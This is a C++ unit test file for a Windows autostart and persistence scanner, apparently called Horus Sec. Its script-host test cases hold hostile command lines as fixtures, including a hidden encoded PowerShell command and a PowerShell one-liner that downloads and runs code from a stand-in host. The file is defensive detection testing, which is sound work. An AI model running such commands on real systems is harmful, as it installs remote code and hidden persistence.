// Rules of the portable core, with the same cases Horus Sec v0.7 (PowerShell) judged the same way.
#include "horus/core.h"

#include <cstdio>
#include <string>

static int failed = 0, passed = 0;
#define CHECK(cond) do { if (cond) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s\n", __FILE__, __LINE__, #cond); } } while (0)
#define EQ(a, b) do { auto _a = (a); auto _b = (b); if (_a == _b) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s == %s  (got \"%s\")\n", __FILE__, __LINE__, #a, #b, std::string(_a).c_str()); } } while (0)

using namespace horus;

static FileInfo file(const std::string& p, bool exists, const std::string& sig) { FileInfo f; f.path = p; f.exists = exists; f.signature = sig; return f; }

int main() {
    // command lines as Windows stores them
    EQ(exeFromCommand(R"("C:\Program Files\App\app.exe" --start)"), std::string(R"(C:\Program Files\App\app.exe)"));
    EQ(exeFromCommand(R"(C:\Program Files\App\app.exe --start)"), std::string(R"(C:\Program Files\App\app.exe)"));
    EQ(exeFromCommand(R"(C:\Users\x\AppData\Roaming\upd.dll,Start)"), std::string(R"(C:\Users\x\AppData\Roaming\upd.dll)"));
    EQ(exeFromCommand(R"(\??\C:\Windows\system32\drivers\x.sys)"), std::string(R"(C:\Windows\system32\drivers\x.sys)"));
    EQ(exeFromCommand(R"(\SystemRoot\System32\svchost.exe -k netsvcs)"), std::string(R"(C:\Windows\System32\svchost.exe)"));
    EQ(exeFromCommand(R"(system32\DRIVERS\acpi.sys)"), std::string(R"(C:\Windows\system32\DRIVERS\acpi.sys)"));
    EQ(exeFromCommand("   "), std::string(""));
    EQ(exeFromCommand("notepad"), std::string("notepad"));

    // where any program can write
    CHECK(userWritable(R"(C:\Users\x\AppData\Local\Temp\a.exe)"));
    CHECK(userWritable(R"(C:\ProgramData\x\y.exe)"));
    CHECK(userWritable(R"(C:\Users\Public\a.exe)"));
    CHECK(userWritable(R"(C:\Users\x\Downloads\setup.exe)"));
    CHECK(!userWritable(R"(C:\Program Files\App\app.exe)"));
    CHECK(!userWritable(R"(C:\Windows\System32\cmd.exe)"));

    // v0.7 Judge
    EQ(judge(FileInfo{}), std::string("none"));
    EQ(judge(file(R"(C:\gone.exe)", false, "")), std::string("missing"));
    EQ(judge(file(R"(C:\Program Files\A\a.exe)", true, "Valid")), std::string("ok"));
    EQ(judge(file(R"(C:\Program Files\WindowsApps\x\a.exe)", true, "NotSigned")), std::string("ok"));
    EQ(judge(file(R"(C:\Users\x\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk)", true, "UnknownError")), std::string("ok"));
    EQ(judge(file(R"(C:\Users\x\AppData\Roaming\run.ps1)", true, "NotSigned")), std::string("script-writable"));
    EQ(judge(file(R"(C:\Tools\run.bat)", true, "NotSigned")), std::string("ok"));
    EQ(judge(file(R"(C:\Tools\a.exe)", true, "NotSigned")), std::string("unsigned"));
    EQ(judge(file(R"(C:\Tools\a.exe)", true, "HashMismatch")), std::string("unsigned"));

    // persistence: signed is quiet; unsigned in a writable folder is high and an indicator; unsigned elsewhere is medium
    std::vector<Autostart> items = {
        {"run", "OneDrive", "HKCU\\...\\Run", "\"C:\\Program Files\\OneDrive\\OneDrive.exe\" /background", "Current user", file("C:\\Program Files\\OneDrive\\OneDrive.exe", true, "Valid")},
        {"run", "Updater", "HKCU\\...\\Run", "C:\\Users\\x\\AppData\\Roaming\\upd\\upd.exe", "Current user", file("C:\\Users\\x\\AppData\\Roaming\\upd\\upd.exe", true, "NotSigned")},
        {"service", "OldVpn", "Services", "C:\\Tools\\vpn.exe", "LocalSystem", file("C:\\Tools\\vpn.exe", true, "NotSigned")},
        {"task", "\\Gone", "Tasks", "C:\\Gone\\x.exe", "LocalSystem", file("C:\\Gone\\x.exe", false, "")},
    };
    int unsignedCount = -1;
    auto fs = checkAutostarts(items, &unsignedCount);
    EQ(std::to_string(fs.size()), std::string("3"));
    EQ(std::to_string(unsignedCount), std::string("2"));
    CHECK(fs[0].key == "run-unsigned:Updater" && fs[0].sev == Sev::High && fs[0].ioc);
    CHECK(fs[1].key == "service-unsigned:OldVpn" && fs[1].sev == Sev::Med && !fs[1].ioc);
    CHECK(fs[1].title.find("SYSTEM") != std::string::npos);
    CHECK(fs[2].key == "task-missing:\\Gone" && fs[2].sev == Sev::Low);
    CHECK(fs[0].attack == std::vector<std::string>{"T1547.001"});

    // remote-control tools
    EQ(remoteTool("AnyDesk.exe --service"), std::string("anydesk"));
    EQ(remoteTool("C:\\Program Files\\TeamViewer\\TeamViewer_Service.exe"), std::string("teamviewer"));
    EQ(remoteTool("OneDrive"), std::string(""));
    auto rat = checkRemoteTools({{"service", "AnyDesk", "Services", "\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --service", "LocalSystem", {}}});
    CHECK(rat.size() == 1 && rat[0].key == "rat:anydesk");

    // JSON stays valid with quotes, backslashes and Arabic
    const std::string j = toJson(fs);
    CHECK(j.find("\"key\":\"run-unsigned:Updater\"") != std::string::npos);
    CHECK(j.find("C:\\\\Users\\\\x") != std::string::npos);
    CHECK(j.find("مش موقّع") != std::string::npos);

    // signed script hosts: the arguments decide (v0.7 let all of these through because the host is signed)
    {
        auto ps = file(R"(C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe)", true, "Valid");
        auto ws = file(R"(C:\Windows\System32\wscript.exe)", true, "Valid");
        auto rd = file(R"(C:\Windows\System32\rundll32.exe)", true, "Valid");
        auto cm = file(R"(C:\Windows\System32\cmd.exe)", true, "Valid");
        std::vector<Autostart> h = {
            {"task", "\\Upd", "Tasks", "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA==", "SYSTEM", ps},
            {"task", "\\Cfg", "Tasks", "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('https://x.example/a')\"", "Current user", ps},
            {"run", "Helper", "HKCU\\...\\Run", "wscript.exe //B \"C:\\Users\\x\\AppData\\Roaming\\h\\h.vbs\"", "Current user", ws},
            {"run", "Dll", "HKCU\\...\\Run", "rundll32.exe C:\\Users\\x\\AppData\\Local\\d\\d.dll,Start", "Current user", rd},
            {"task", "\\Quiet", "Tasks", "powershell.exe -WindowStyle Hidden -File \"C:\\Program Files\\Vendor\\tray.ps1\"", "Current user", ps},
            {"task", "\\Env", "Tasks", "cmd.exe /c %APPDATA%\\x\\run.bat", "Current user", cm},
            // quiet: Windows' own uses and a script from Program Files
            {"run", "Ok1", "HKLM\\...\\Run", "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL", "All users", rd},
            {"task", "\\Ok2", "Tasks", "powershell.exe -NoProfile -File \"C:\\Program Files\\Vendor\\clean.ps1\"", "SYSTEM", ps},
            {"task", "\\Ok3", "Tasks", "C:\\Users\\x\\AppData\\Local\\Discord\\Update.exe --processStart Discord.exe", "Current user",
             file(R"(C:\Users\x\AppData\Local\Discord\Update.exe)", true, "Valid")},
        };
        auto s = checkScriptHosts(h);
        CHECK(s.size() == 6);
        if (s.size() == 6) {
            CHECK(s[0].key == "script-host:task:\\Upd" && s[0].sev == Sev::High && s[0].ioc);
            CHECK(s[1].key == "script-host:task:\\Cfg" && s[1].sev == Sev::High && s[1].ioc);
            CHECK(s[2].key == "script-host:run:Helper" && s[2].sev == Sev::High && !s[2].ioc);
            CHECK(s[3].key == "script-host:run:Dll" && s[3].sev == Sev::Med);
            CHECK(s[4].key == "script-host:task:\\Quiet" && s[4].sev == Sev::Med);
            CHECK(s[5].key == "script-host:task:\\Env" && s[5].sev == Sev::High);
            CHECK(s[0].attack.size() >= 2 && s[0].attack[0] == "T1053.005");
        }
        // signature check alone sees none of them (the gap this rule closes)
        CHECK(checkAutostarts(h).empty());
        // a bare "-e" with a short word is not an encoded command (e.g. -ExecutionPolicy Bypass is caught by nothing here)
        std::vector<Autostart> ep = {{"task", "\\Ep", "Tasks", "powershell -ExecutionPolicy Bypass -File \"C:\\Program Files\\V\\a.ps1\"", "SYSTEM", ps}};
        CHECK(checkScriptHosts(ep).empty());
    }

    std::printf("%d passed, %d failed\n", passed, failed);
    return failed ? 1 : 0;
}
